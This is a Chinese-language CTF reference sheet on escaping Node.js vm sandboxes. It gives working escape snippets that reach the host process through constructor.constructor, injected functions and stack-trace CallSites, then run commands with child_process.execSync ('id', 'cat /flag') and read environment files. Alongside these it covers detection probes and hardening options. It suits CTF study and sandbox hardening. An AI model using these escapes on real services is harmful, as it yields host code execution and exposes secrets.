---
title: "CTF Misc - Node.js 沙箱逃逸"
categories: ["misc"]
topics:
  - "node:vm 的隔离边界与同进程事实"
  - "constructor.constructor 到 process 的链路"
  - "require/child_process 的多条获取路径"
  - "栈追踪与 async_hooks 侧信道"
  - "宿主回调、Proxy 与原型污染"
  - "codeGeneration/权限模型与 isolated-vm"
signals:
  - "代码出现 vm.runInNewContext / vm.createContext / new vm.Script"
  - "启动参数含 --experimental-permission 或 --allow-fs-read"
  - "package.json 依赖 vm2 或 isolated-vm"
  - "报错原文 Code generation from strings disallowed for this context"
  - "报错原文 process is not defined 或 require is not defined"
  - "上下文对象为 {} 且注入了 global/Buffer/console"
load_when: "遇到 Node.js vm/eval 沙箱题、需要从沙箱内取得 process 或排查逃逸失败原因时加载"
---

# CTF Misc - Node.js 沙箱逃逸

> **适用版本**：Node.js 16/18/20/22/24（`node:vm` 全系）、vm2 3.9.x（已弃维护）、isolated-vm 4.x/5.x、V8 10.x-13.x
> **最后更新**：2026-12-13
> **覆盖**：vm 边界与 `constructor.constructor` 链、require 多路径、栈追踪侧信道、宿主回调与原型污染、权限模型与 isolated-vm 的真实隔离
> **参考**：Node.js `vm` 文档、Node.js Permission Model 文档、vm2、isolated-vm、V8 文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

Node 沙箱题只有一条主线：从"被限制的上下文"里拿到"宿主 realm 的对象"。所有原语都在找这条链的断点，而不是找漏洞。先判断沙箱实现者是谁，再决定花几分钟还是几小时。

- 看到 `vm.runInNewContext(code, sandbox)` → 裸 `vm`，官方文档明说它不是安全机制，直奔 `this.constructor.constructor`。
- 看到 `vm.createContext(sandbox, { codeGeneration: { strings: false } })` → 代码生成被禁，`Function(...)`/`eval` 会抛 `EvalError`，必须换原语。
- 看到 `new vm.Script(code).runInContext(ctx)` → 同裸 vm，只是预编译；逃逸面一致，但错误栈更干净便于定位。
- 看到 `vm.runInThisContext(code)` → 直接在宿主上下文执行，没有任何隔离，等于 `eval`。
- 看到 `eval(userInput)` 或 `new Function(userInput)` → 不是沙箱，是直接执行；只需处理关键字过滤。
- 看到 `require('vm2')` 且版本 ≤ 3.9.19 → 存在历史逃逸面（2023 年连续多枚），优先试公开 PoC 而不是自研。
- 看到 `isolated-vm` → 真正的 V8 Isolate 边界，除非能影响宿主回调，否则不要硬刚。
- 看到 `--frozen-intrinsics` → 内建原型被冻结，原型污染类原语失效，"污染 `Object.prototype` 再等宿主调用"的路子走不通。
- 看到 `--experimental-permission` / `--allow-fs-read` → 进程级权限模型，逃逸到 `process` 也不一定能读文件，要看 `--allow-fs-read` 的白名单。
- 看到报错 `Code generation from strings disallowed for this context` → 确认 `codeGeneration.strings=false`，任何 `Function` 构造都不可用。
- 看到报错 `process is not defined` 或 `require is not defined` → 沙箱环境已隔离全局，但往往还留着 `this.constructor` 这类原型链缺口。
- 看到 `worker_threads` + `resourceLimits` → 隔离靠独立线程而非 context，逃逸要跨线程，方向转为观察 `postMessage` 的序列化边界。

判据对应的下一步：

- 沙箱是 `{}` 且注入了 `console`/`Buffer`/`setTimeout` → 先试注入函数本身的 `.constructor`，比试 `this.constructor` 更快。
- `this.constructor.constructor('return process')()` 返回 undefined → 说明沙箱全局用 `Object.create(null)`，改从注入对象上找原型。
- `Function` 不可用但 `eval` 可用 → 试 `eval('this')` 看能否拿到宿主 global，再顺着原型链找。
- 能拿到 `process` 但没有 `require` → 试 `process.mainModule.require`、`module.constructor._load`、`process.binding('spawn_sync')` 三条。
- 全部被拦但能返回值 → 转向侧信道：用 `Error.prepareStackTrace` 与 `CallSite.getFunction()` 读宿主栈帧。
- 连侧信道都被拦 → 判定为 isolated-vm 或独立进程，改为攻击业务逻辑（如 `postMessage` 数据校验）。

按序补测，命中即止：

1. `node -e 'console.log(process.version)'` 或响应头确认 Node 版本。
2. 在沙箱里 `console.log(typeof this, typeof process, typeof require)`，确认注入面。
3. `console.log(this.constructor === Object, typeof this.constructor.constructor)`，判断原型链是否泄漏到宿主。
4. `try { Function('return 1')() } catch (e) { console.log(e.name, e.message) }`，确认代码生成是否被禁。
5. `console.log(typeof globalThis, typeof module, typeof Buffer)`，找遗留的宿主对象。
6. 提交一个会抛错的语句看栈帧，栈里是否出现宿主文件路径。

## 核心知识点

### node:vm 的隔离边界

- `vm` 提供的是**新的 V8 context**，不是新的进程、线程或 isolate；同一进程内共享内存与句柄，逃逸后可直接读写宿主对象。
- Node 官方文档在 `vm` 模块开头就写明：它不是安全机制，不能用来运行不可信代码。
- `vm.createContext(sandbox)` 把传入对象"上下文化"为新的全局对象；`sandbox` 本身仍是在宿主 realm 创建的对象。
- 新 context 有自己的 `Object`、`Array`、`Function`、`Error` 等内建对象，`instanceof` 跨边界恒为 false，这是判断"是否跨了 realm"的最快方法。
- `vm.runInNewContext` 每次调用都新建 context；`vm.runInContext` 复用已有 context，后者更适合多轮交互题。
- `vm.Script` 的 `cachedData` 只影响编译速度，不改变隔离强度。
- `microtaskMode: 'afterEvaluate'` 会让微任务在当前脚本结束后立即清空，影响 `Promise` 时序，但不构成安全边界。
- `vm` 的 context 与主线程共用一个事件循环，沙箱里 `while(true)` 会直接卡死宿主，这也是"同进程"的直接证据。

| 用法 | 实际隔离级别 | 逃逸难度 |
| --- | --- | --- |
| `eval` / `new Function` | 无 | 直接执行 |
| `vm.runInThisContext` | 无（同一 context） | 直接执行 |
| `vm.runInNewContext` | 新 context，同 isolate | 低 |
| `vm2` | 语法层代理包装 | 中（历史漏洞多） |
| `worker_threads` | 新线程，同进程 | 中高 |
| `isolated-vm` | 新 V8 Isolate | 高 |
| 子进程 + 权限模型 | 新进程 | 很高 |

### constructor.constructor 链

- 任何函数对象的 `constructor` 都是 `Function`；`Function` 的构造函数体在当前 realm 里求值，因此 `fn.constructor('return process')()` 返回的是 **fn 所在 realm** 的 `process`。
- 沙箱里的 `this` 是上下文化的全局对象，其原型链往往仍指向宿主 `Object.prototype`，于是 `this.constructor` 是宿主 `Object`，再 `.constructor` 就是宿主 `Function`。
- 判据：`this.constructor.constructor === Function` 在沙箱内为 false（跨 realm），但 `this.constructor.constructor('return typeof process')()` 返回 `"object"` 就说明命中了宿主。
- 用 `Object.create(null)` 作为沙箱对象能切断这条链，此时 `this.constructor` 为 undefined，是最小成本的加固。
- 注入进沙箱的宿主函数同样危险：`sandbox.fn = () => {}` 之后，`fn.constructor('return process')()` 直接成功。
- 注入的宿主对象上的 getter/setter 也会把宿主函数带进来，例如 `sandbox.console = console` 里的 `console.log` 是宿主函数。
- 如果 `Function` 被删但 `eval` 还在，`eval` 仍在本 realm 求值，但作用域链受限，需要配合 `this` 才能跳出。
- `async function(){}` 与 `function*(){}` 的 constructor 同样是 `Function`，被过滤时容易漏。

```js
const vm = require('node:vm');
const sandbox = {};
vm.createContext(sandbox);
vm.runInContext(`
  const hostProcess = this.constructor.constructor('return process')();
  hostProcess.mainModule.require('child_process').execSync('id').toString()
`, sandbox);
```

### require 与 child_process 的获取路径

- `process.mainModule.require('child_process')`：CJS 下最直接，`mainModule` 在 ESM 入口下可能为 undefined。
- `module.constructor._load('child_process')`：`module` 若被注入或用 `process.mainModule` 拿到，`Module._load` 是内部加载器。
- `process.binding('spawn_sync')`：绕过 `child_process` 直接调内部绑定，参数复杂但不受模块层过滤影响。
- `process.dlopen(module, path)`：加载原生 `.node` 插件，等于原生代码执行；需要能写文件。
- `require.cache` / `require.resolve`：拿到已加载模块的引用，常用来绕过"禁止新 require"的限制。
- ESM 环境下 `import('node:fs')` 在 vm 里默认抛错，除非 `importModuleDynamically` 回调被显式提供。
- `globalThis.process` 在宿主 context 里恒存在，只要拿到宿主 `this` 就等于拿到 `process`。
- `process.env` 与 `process.argv` 常直接泄露 flag 路径或密钥，拿到 `process` 后先看这两个再考虑 RCE。

```js
const p = this.constructor.constructor('return process')();
p.mainModule.require('child_process').execSync('cat /flag').toString();
// 备用：p.binding('spawn_sync') / p.dlopen
```

### 栈追踪与 async_hooks 侧信道

- `Error.prepareStackTrace = (e, frames) => frames` 之后，`new Error().stack` 变成 `CallSite` 数组，可以逐帧读取宿主信息。
- `CallSite.getThis()` 返回该帧的 `this`；如果栈上有一帧是宿主函数，`getThis()` 可能直接把宿主对象递出来。
- `CallSite.getFunction()` 返回函数对象，`getFunction().constructor` 就是宿主 `Function`，可绕过沙箱对 `this` 的清洗。
- `Error.captureStackTrace(obj)` 可把栈挂到任意对象上，便于在沙箱里构造而不触发额外异常。
- `async_hooks.executionAsyncResource()` 返回当前异步资源的宿主对象（如 `FSReqCallback`），其原型链在宿主 realm。
- `process.getActiveResourcesInfo()` 能列出宿主活跃句柄，是判断"我是否真的在沙箱里"的侧信道。
- 这些原语不依赖 `Function` 构造，因此在 `codeGeneration.strings=false` 时仍然可用。
- 判据：`new Error().stack` 里出现 `/node:internal/` 或宿主 `.js` 路径，说明栈帧没有被清洗。

```js
const frames = (() => {
  const old = Error.prepareStackTrace;
  Error.prepareStackTrace = (_, f) => f;
  const s = new Error().stack;
  Error.prepareStackTrace = old;
  return s;
})();
const hostFn = frames.map(f => f.getFunction && f.getFunction()).find(Boolean);
hostFn.constructor('return process')().exit();
```

### 宿主回调与原型污染

- 沙箱对象上的 `toString`/`valueOf`/`Symbol.toPrimitive` 会被宿主代码隐式调用，回调执行时能观察宿主行为，但不能直接换 realm。
- `Proxy` 的 `getPrototypeOf`/`get` 陷阱在宿主对象被访问时触发，若陷阱函数本身来自宿主，`trap.constructor` 即宿主 `Function`。
- `util.inspect.custom` 符号被 `console.log` 调用，`this` 是沙箱对象，但调用栈在宿主，是栈追踪原语的入口之一。
- `JSON.stringify` 会调用 `toJSON`；若宿主对沙箱返回值做序列化，可以借机把宿主对象塞进返回值。
- 原型污染（改 `Object.prototype`）在 `--frozen-intrinsics` 下失效；未冻结时可影响宿主的库代码，属于"延迟逃逸"。
- `Symbol.hasInstance`、`Symbol.iterator` 等内置符号在宿主与沙箱之间传递时不会自动跨 realm 转换，误用会导致 `TypeError`，也是判断边界的信号。
- 若宿主用 `structuredClone` 或 `postMessage` 传数据，函数与原型全部丢失，只剩纯数据，此时只能走逻辑漏洞。
- 沙箱里创建的 `Promise` 与宿主 `Promise` 不是同一个类，`await` 沙箱 thenable 时走的是宿主微任务队列，时序可被观测。

```js
// 借宿主注入函数的原型链逃逸
sandbox.log = console.log;      // 宿主函数
vm.runInContext('log.constructor("return process")().exit(0)', sandbox);
```

### 缓解措施与真实边界

- `vm.createContext(obj, { codeGeneration: { strings: false, wasm: false } })` 关闭字符串代码生成，`eval`/`Function` 抛 `EvalError`，但仍不阻止原型链与宿主回调。
- 启动参数 `--disallow-code-generation-from-strings` 是进程级等价开关，对所有 context 生效。
- `--frozen-intrinsics`（实验性）冻结内建对象与原型，能挡住原型污染，不阻止 `constructor.constructor`。
- Node 权限模型（`--experimental-permission`，Node 23 起可用 `--permission`）限制文件、子进程、worker、addon，需要显式 `--allow-fs-read=/flag`。
- 权限模型不改变 JS 层的 realm 边界，逃逸后仍受其约束：能执行代码 ≠ 能读文件。
- `worker_threads` 用 `resourceLimits` 限制堆与栈，但线程与主进程共享文件描述符与环境变量。
- `isolated-vm` 起真正的 V8 Isolate，`ivm.Context` 之间不能直接传对象，只能传 `Reference` 与可序列化值，是目前最接近安全的方案。
- 最稳妥的做法是"子进程 + 权限模型 + seccomp/容器"，把不可信代码放到独立进程里，出事最多丢一个进程。

```js
const vm = require('node:vm');
const ctx = vm.createContext(Object.create(null), {
  codeGeneration: { strings: false, wasm: false },
  microtaskMode: 'afterEvaluate',
});
```

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/语义层（node:vm 与 Isolate 的关系、codeGeneration 的语义是否还成立）｜L2 实现/库层（vm2、isolated-vm、worker_threads 的具体版本行为）｜L3 工具/环境层（Node 主版本的默认开关、Permission Model 的入口参数）｜L4 题型/出题层（CTF 还出不出逃逸题、给的是源码还是黑盒接口）；L1 是最该先钉死的一层，因为官方文档从 Node 16 到 24 一直写着 vm 不是安全机制。
- **L1｜vm 不是安全边界**：仍然成立（且被官方反复强调）。vm 模块创建的 context 与宿主同进程、同 isolate，逃逸不需要漏洞而是设计使然；把不可信代码扔进 vm.runInNewContext 就等于让它和宿主共享堆与事件循环，这条判据与 Node 版本无关，只与"是否同进程"有关。
- **L1｜codeGeneration.strings=false**：仍然成立。禁用字符串代码生成后，new Function 与 eval 抛 "Code generation from strings disallowed for this context"，但 vm 编译期的 escape 动作不经过这条检查；它只有与"移除所有函数构造器入口"同时使用时才有意义。
- **L2｜constructor.constructor 链**：条件可用。只要用户代码能拿到任意宿主函数或对象，就能沿 obj.constructor.constructor 取回 Function 再回到宿主 realm；Object.create(null) 能切断多数原型链但宿主注入的 console.log、回调用参数传入的对象仍然危险，判据是检查回传值里有没有非本地对象。
- **L2｜require 相关逃逸路径**：窗口收窄。process.mainModule 在 ESM 下是 undefined 且自 Node 14 起标记废弃（DEP0144），process.binding 自 Node 14 起走 DEP0111，老 writeup 里的 process.mainModule.require('child_process') 在 Node 20/22 上多半直接报错；仍在维护的路径是 module.constructor._load 与 process.dlopen 这类半内部接口，它们没有废弃承诺，所以更值得防。
- **L2｜vm2 3.9.19**：已失效。作者在 2023 年宣布停止维护，npm 上标了 deprecated，最后一版 3.9.19 前后集中爆出多条沙箱逃逸且不再修；2024 年后仍在用 vm2 的项目应视为"已知可逃逸"，判据是看依赖树里 vm2 的 deprecated 告警。
- **L2｜isolated-vm 4.x/5.x**：条件可用。它给的是真正独立的 isolate，跨边界只传可序列化值与 ExternalCopy，逃逸难度从"找引用"变成"找跨边界序列化的漏洞"；但 5.x 需要匹配 V8 版本编译，Node 主版本一升就要重编，装不上是常态而不是异常。
- **L3｜Node Permission Model**：条件可用。20.x（2023）引入的是 --experimental-permission，22.13 与 23.5 起改名为 --permission，配套 --allow-fs-read、--allow-fs-write、--allow-child-process 一类白名单；它能挡住子进程与任意文件读写，但挡不住同进程内的内存与原型污染，别把它当沙箱。
- **L3｜--frozen-intrinsics**：条件可用。它冻结内建原型，切断原型污染与部分 Function 入口的重写，但仍是实验性开关，且会与某些依赖改原型的库冲突；用来加固可以，用来做安全边界不行。
- **L3｜栈追踪侧信道**：仍然成立。Error.prepareStackTrace 加 CallSite.getFunction/getThis 能从不完全受限的 context 里摸回宿主对象，async_hooks.executionAsyncResource 与 process.getActiveResourcesInfo 也能侧漏宿主状态；这些接口在 V8 13.x 与 Node 24 上依旧存在，任何"只给 error 对象"的沙箱都该被这样测。
- **L4｜题型形态**：仍然成立但更偏源码审计。早期题给一段 vm.runInNewContext 让直接逃逸，2023 年后更多给完整服务端源码让找"用户可控数据如何流到宿主回调"，答题重点从构造 payload 变成指出边界在哪里被跨过；structuredClone 与 postMessage 丢原型这一层也常被拿来当"看似安全"的干扰项。
- **验证**：node -p "process.version" 与 node -p "typeof process.mainModule" 确认主版本与废弃路径现状，再在题目给的 context 里跑 Object.getPrototypeOf(x).constructor.constructor('return process')() 看是否报错，最后用 node --permission --allow-fs-read=./* 起同一服务观察哪些操作被拒，三处结果决定本文哪几条逃逸路径仍成立。

## 攻击链与解题流程

### Step 1 指纹与隔离级别判定

**目的**：确定是裸 vm、vm2、还是 independent isolate，避免在不可行的方向上耗尽时间。
**命令**：
```bash
node -e 'console.log(process.version)'
npm ls vm2 isolated-vm 2>/dev/null
grep -rn "runInNewContext\|createContext\|new vm.Script\|vm2" src/ | head
```
**失败分支**：源码不可得时用行为指纹——`typeof this.constructor.constructor` 返回 function 且 `Function('return 1')` 成功，基本确定是裸 vm 且代码生成未禁。

### Step 2 探测注入面与原型链

**目的**：列出沙箱里所有宿主来源的对象，它们是逃逸链的起点。
**命令**：
```js
console.log(Object.keys(globalThis).join(','));
console.log(typeof this.constructor, typeof this.constructor.constructor);
console.log(Object.getPrototypeOf(this) === Object.prototype);
```
**失败分支**：`Object.getPrototypeOf(this)` 为 null 说明沙箱用 `Object.create(null)`，改从注入的 console/Buffer/定时器上找宿主函数。

### Step 3 取得 process

**目的**：拿到宿主 `process` 对象，这是从"能执行 JS"到"能操作系统"的分界。
**命令**：
```js
const p = this.constructor.constructor('return process')();
console.log(p.version, Object.keys(p.env).length);
// 备选：注入函数
// log.constructor('return process')()
```
**失败分支**：抛 `EvalError` 说明代码生成被禁，转 Step 3b：用 `Error.prepareStackTrace` + `CallSite.getFunction()` 从宿主栈帧取函数；仍失败则判定为 isolated-vm。

### Step 4 取得 require 与命令执行

**目的**：从 `process` 走到子进程或文件读写，形成可验证的效果。
**命令**：
```js
const cp = p.mainModule.require('child_process');
console.log(cp.execSync('id').toString());
// 无 mainModule 时：
// p.binding('spawn_sync') / module.constructor._load('child_process')
```
**失败分支**：`mainModule` 为 undefined（ESM 入口）时改走 `module.constructor._load`；连 `module` 都没有就试 `p.binding('fs')` 直接读文件，绕开 `require`。

### Step 5 绕权限模型与取 flag

**目的**：在 Node 权限模型或只读文件系统下仍然把 flag 取出来。
**命令**：
```bash
node --permission --allow-fs-read=/flag exploit.js
node -e 'const p=require("process");console.log(p.env.FLAG_PATH)'
```
**失败分支**：`ERR_ACCESS_DENIED` 说明文件不在白名单，改读已允许的路径（`/proc/self/environ`、`/etc/hostname`）或从 `process.env` 直接拿 flag；若权限模型连 `child_process` 都禁，改用纯 JS 计算把答案算出来。

## 常见变体与绕过

- **沙箱对象为 `Object.create(null)`**：机制是切断原型链；判据是 `this.constructor` 为 undefined，改从注入函数上取 `constructor`。
- **注入 console/Buffer**：机制是把宿主对象直接放进沙箱；判据是 `typeof console.log === 'function'` 且 `console.log.constructor !== Function`（跨 realm）。
- **禁用代码生成**：机制是 `codeGeneration.strings=false`；判据是 `Function("return 1")` 抛 `EvalError`，改用栈追踪原语。
- **vm2 包装**：机制是 Proxy 代理全局与 `Function`；判据是 `typeof this.constructor` 为 function 但 `this.constructor('return process')` 被拦，试历史 PoC。
- **isolated-vm**：机制是独立 Isolate；判据是跨边界对象全部变成 `Reference`，无法直接访问属性。
- **ESM 入口**：机制是 `mainModule` 为 undefined；判据是 `p.mainModule` 空但 `p.argv` 有值，改用 `module.constructor._load`。
- **动态 import 可用**：机制是 `importModuleDynamically` 回调被提供；判据是 `import('node:fs')` 返回 Promise 而非抛错。
- **worker 隔离**：机制是代码跑在 `worker_threads`；判据是 `require('worker_threads').isMainThread` 为 false，需跨线程取数据。
- **全局被冻结**：机制是 `--frozen-intrinsics`；判据是 `Object.isFrozen(Object.prototype)` 为 true，原型污染失效。
- **权限模型**：机制是 `--permission` 白名单；判据是读文件抛 `ERR_ACCESS_DENIED`，需找白名单内的路径。
- **错误被吞**：机制是宿主 `try/catch` 包住 `runInContext`；判据是回显只有固定字符串，改用返回值或时序侧信道。

## 工具与脚本模板

- `node --inspect-brk exploit.js`：断在沙箱调用前，直接在 DevTools 里检查 `sandbox` 对象的属性。
- `node -e 'console.log(process.version)'`：确认版本，决定 vm2/权限模型是否适用。
- `npm ls vm2 isolated-vm vm`：列出实际安装的沙箱库与版本。
- `vm2`：`new VM().run(code)`，历史版本有逃逸链，做题时优先查版本。
- `isolated-vm`：`new ivm.Isolate({ memoryLimit: 128 })`，用来对照"真隔离"的行为差异。
- `node --experimental-permission --allow-fs-read=/flag`：复现权限模型，验证逃逸后是否仍读不到文件。
- `node --frozen-intrinsics`：验证原型污染类原语是否失效。
- `node --disallow-code-generation-from-strings`：验证 `EvalError` 分支。
- `acorn` / `esprima`：解析目标源码，自动定位 `vm.*` 与 `eval` 调用点。
- `js-beautify` / `prettier`：还原被压缩的沙箱实现，便于读过滤逻辑。
- `semgrep --config p/javascript`：批量扫描 `runInNewContext`、`eval`、`child_process` 模式。
- `strace -f -e trace=execve`：确认逃逸后是否真的起了子进程。

最小逃逸探针（打印每一步的判定结果，不直接执行命令）：

```js
const vm = require('node:vm');
const sandbox = { log: console.log };
vm.createContext(sandbox);

const probe = `
  const r = {};
  r.hasProcess = typeof process;
  r.thisCtor = typeof this.constructor;
  try { r.gen = this.constructor.constructor('return typeof process')(); }
  catch (e) { r.gen = e.name + ': ' + e.message; }
  try { r.injected = log.constructor('return typeof process')(); }
  catch (e) { r.injected = e.name; }
  r.frozen = Object.isFrozen(Object.prototype);
  JSON.stringify(r);
`;
console.log(vm.runInContext(probe, sandbox));
```

AST 定位（Node 侧，找出所有可能执行用户代码的位置）：

```js
const acorn = require('acorn');
const src = require('fs').readFileSync(process.argv[2], 'utf8');
const ast = acorn.parse(src, { ecmaVersion: 2022, sourceType: 'module' });
const hits = [];
(function walk(n) {
  if (!n || typeof n.type !== 'string') return;
  if (n.type === 'CallExpression' && n.callee.type === 'MemberExpression') {
    const m = n.callee.object.name + '.' + n.callee.property.name;
    if (/vm\.(runIn|createContext|Script)|eval|Function/.test(m)) hits.push(m);
  }
  for (const k of Object.keys(n)) {
    const v = n[k];
    if (Array.isArray(v)) v.forEach(walk); else if (v && typeof v === 'object') walk(v);
  }
})(ast);
console.log([...new Set(hits)]);
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `this.constructor.constructor('return process')()` 返回 undefined | 沙箱对象用 `Object.create(null)`，或全局被清洗 | 改从注入的宿主函数（`console.log`、`Buffer`）取 `constructor` |
| 沙箱内 `({}).constructor.constructor('return process')()` 抛 ReferenceError | 对象字面量在沙箱 realm 创建，`Function` 也是沙箱的 | 必须用跨 realm 的 `this` 或注入函数，不能用沙箱自建对象 |
| `Function(...)` 抛 `EvalError` | `codeGeneration.strings=false` | 改用栈追踪/`async_hooks` 原语，不要反复试 eval |
| 拿到 `process` 但 `require` 未定义 | 沙箱只注入了 process 的部分属性 | 用 `process.mainModule.require` 或 `module.constructor._load` |
| `mainModule` 为 undefined | ESM 入口没有 CJS 主模块 | 改用 `process.binding` 或注入的模块对象 |
| 读文件抛 `ERR_ACCESS_DENIED` | Node 权限模型白名单未覆盖该路径 | 改读白名单内路径，或从 `process.env`/`argv` 取答案 |
| vm2 的 PoC 直接报错 | 版本已修补，或代码在 isolated-vm 里 | 先确认库与版本，再决定是否换原语 |
| 栈帧里全是 `node:internal` | 栈被清洗，或运行在 worker 里 | 换 `async_hooks` 侧信道，或判定隔离级别后止损 |

验证：

- 验证：探针输出的 `gen` 字段为 `"object"`，才算真的拿到了宿主 `process`，否则只是沙箱内的同名对象。
- 验证：`instanceof` 跨边界为 false 且 `Object.getPrototypeOf` 链能回到宿主，才算确认 realm 泄漏点。
- 验证：`execSync('id')` 的实际输出与本地同版本 Node 一致，才排除"被 host 包装过的假执行"。
- 验证：在 `--permission` 下复现 `ERR_ACCESS_DENIED`，才算真正走通权限模型分支而不是绕过了它。
- 验证：同一 payload 在 `--frozen-intrinsics` 前后行为差异符合预期，才算定位到具体生效的缓解项。

## 进阶方向

- 系统化对比 `vm`、`vm2`、`isolated-vm`、`worker_threads` 四层在 20 个原语上的拦截率，做一张可复现的矩阵。
- 研究 `Error.prepareStackTrace` 在 Node 22/24 上是否仍能取到宿主帧，量化栈清洗的实际效果。
- 对 `--frozen-intrinsics` 做绕开实验：内建被冻结后，是否仍能通过 `Proxy` 或 `Reflect` 影响宿主行为。
- 测试权限模型与 `process.binding` 的交互，确认"能执行代码但不能读文件"这条边界的真实强度。
- 研究 V8 context 与 isolate 在内存布局上的差异，评估 `ArrayBuffer` 跨 context 传递时的信息泄露面。
- 把真实 CTF 里的逃逸链整理成"原语 → 前置条件 → 失败信号"的决策表，用于自动选择路径。

## 参考来源

- [Node.js `vm` 模块文档](https://nodejs.org/api/vm.html) — 隔离边界说明与 `codeGeneration` 选项（访问于 2026-12-13）
- [Node.js Permission Model 文档](https://nodejs.org/api/permissions.html) — `--allow-fs-read` 等白名单语义（访问于 2026-12-13）
- [Node.js CLI 文档（`--frozen-intrinsics`、`--disallow-code-generation-from-strings`）](https://nodejs.org/api/cli.html) — 启动参数与实验性状态（访问于 2026-12-13）
- [Node.js `worker_threads` 文档](https://nodejs.org/api/worker_threads.html) — `resourceLimits` 与线程边界（访问于 2026-12-13）
- [vm2 项目仓库](https://github.com/patriksimek/vm2) — 已停止维护的沙箱实现与其限制（访问于 2026-12-13）
- [isolated-vm 项目仓库](https://github.com/laverdet/isolated-vm) — V8 Isolate 隔离与 `Reference` 语义（访问于 2026-12-13）
- [MDN：Function 构造函数](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/Function) — `constructor` 与动态代码生成行为（访问于 2026-12-13）
- [V8 官方文档](https://v8.dev/docs) — context/isolate 模型与内建对象（访问于 2026-12-13）
